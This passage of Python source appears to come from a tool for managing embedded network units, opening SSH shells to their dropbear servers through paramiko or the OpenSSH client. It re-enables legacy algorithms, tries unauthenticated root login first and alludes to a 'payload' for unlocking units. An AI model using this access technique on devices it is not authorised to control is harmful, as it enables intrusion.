    def close(self) -> None:
        for fn in (lambda: self.proc.kill(),
                   lambda: shutil.rmtree(self._tmpdir, ignore_errors=True)):
            try:
                fn()
            except Exception:  # noqa: BLE001
                pass


def connect_ssh_cli(host: str, *, port: int = SSH_PORT, username: str = "root",
                    password: str = "", timeout: float = 10.0,
                    source_ip: Optional[str] = None):
    """Open the unit's dropbear with the host's OpenSSH client.

    Raises when no OpenSSH binary exists or the login is refused.
    """
    exe = _ssh_binary()
    if not exe:
        raise RuntimeError("no ssh client on this host")
    env, tmp = _askpass_env(password)
    args = [exe, "-T", "-p", str(port), "-l", username, *CLI_SSH_OPTS]
    if source_ip:
        # -b pins the egress address, so a second unit sharing 192.168.1.1 over
        # another link is reached on its own interface (same reason the sockets
        # bind a source address).
        args += ["-b", source_ip]
    args.append(host)
    proc = subprocess.Popen(args, stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                            stderr=subprocess.STDOUT, text=True, bufsize=1, env=env)
    shell = CliSshShell(proc, tmp)
    # The socket can be up while the login is still being refused, so a live
    # process is not a shell: run a command and require a bare uid.
    try:
        probe = shell.exec("id -u")
    except Exception as e:  # noqa: BLE001
        shell.close()
        raise RuntimeError("ssh login failed: %s" % e)
    lines = [ln.strip() for ln in probe.replace("\r", "").split("\n") if ln.strip()]
    if not lines or not lines[-1].isdigit():
        shell.close()
        raise RuntimeError("ssh login refused: %s"
                           % (probe.strip().replace("\r", "")[:160] or "no uid"))
    return shell


def _connect_ssh_paramiko(host: str, *, port: Optional[int] = None,
                          username: str = "root",
                          password: str = "", timeout: float = 8.0,
                          source_ip: Optional[str] = None):
    """Connect to the device's dropbear with legacy algorithms re-enabled.

    Works on box1/box2 (stock dropbear, 8357) and on a stripped unit's native
    /dropbear once `dropbear_enable=y` starts it - no payload needed. Headless
    units usually allow passwordless root, so none-auth is tried first.
    Raises on failure. Needs paramiko (optional dependency).
    """
    import paramiko  # optional dependency

    port = port or first_open(host, SSH_PORTS) or SSH_PORT
    src = (source_ip, 0) if source_ip else None
    sock = socket.create_connection((host, port), timeout, source_address=src)
    try:
        t = paramiko.Transport(sock, disabled_algorithms={})
    except TypeError:  # very old paramiko: no disabled_algorithms kw
        t = paramiko.Transport(sock)
    _prefer_legacy(t)
    t.start_client(timeout=timeout)
    authed = False
    try:
        t.auth_none(username)
        authed = True
    except Exception:  # noqa: BLE001 - server wants a password
        if password:
            t.auth_password(username, password)
            authed = True
    if not authed:
        t.close()
        raise RuntimeError("ssh auth failed (pass --shell-pass)")
    return _TransportShell(t)


def connect_ssh(host: str, *, port: Optional[int] = None, username: str = "root",
                password: str = "", timeout: float = 8.0,
                source_ip: Optional[str] = None):
    """Open the unit's dropbear, trying paramiko then the system OpenSSH client.

    paramiko handles the modern units; the CLI is what speaks a 2016
    dropbear's group14-sha1 kex that paramiko 5.x no longer implements.
    """
    try:
        return _connect_ssh_paramiko(host, port=port, username=username,
                                     password=password, timeout=timeout,
                                     source_ip=source_ip)
    except Exception as e:  # noqa: BLE001
        err = e
    try:
        p = port or first_open(host, SSH_PORTS, source_ip=source_ip) or SSH_PORT
        return connect_ssh_cli(host, port=p, username=username,
                               password=password, source_ip=source_ip)
    except Exception as e:  # noqa: BLE001
        raise RuntimeError("ssh: paramiko %s; openssh %s" % (err, e))


class _ParamikoShell:
    """exec_command wrapper so SSH and telnet share one interface."""

    def __init__(self, cli):
        self.cli = cli

    def exec(self, cmd: str, settle: float = 0.0) -> str:
        _in, out, err = self.cli.exec_command(cmd, timeout=8)
        return (out.read() + err.read()).decode("utf-8", "replace")

    def close(self) -> None:
        try:
            self.cli.close()
        except Exception:  # noqa: BLE001
            pass
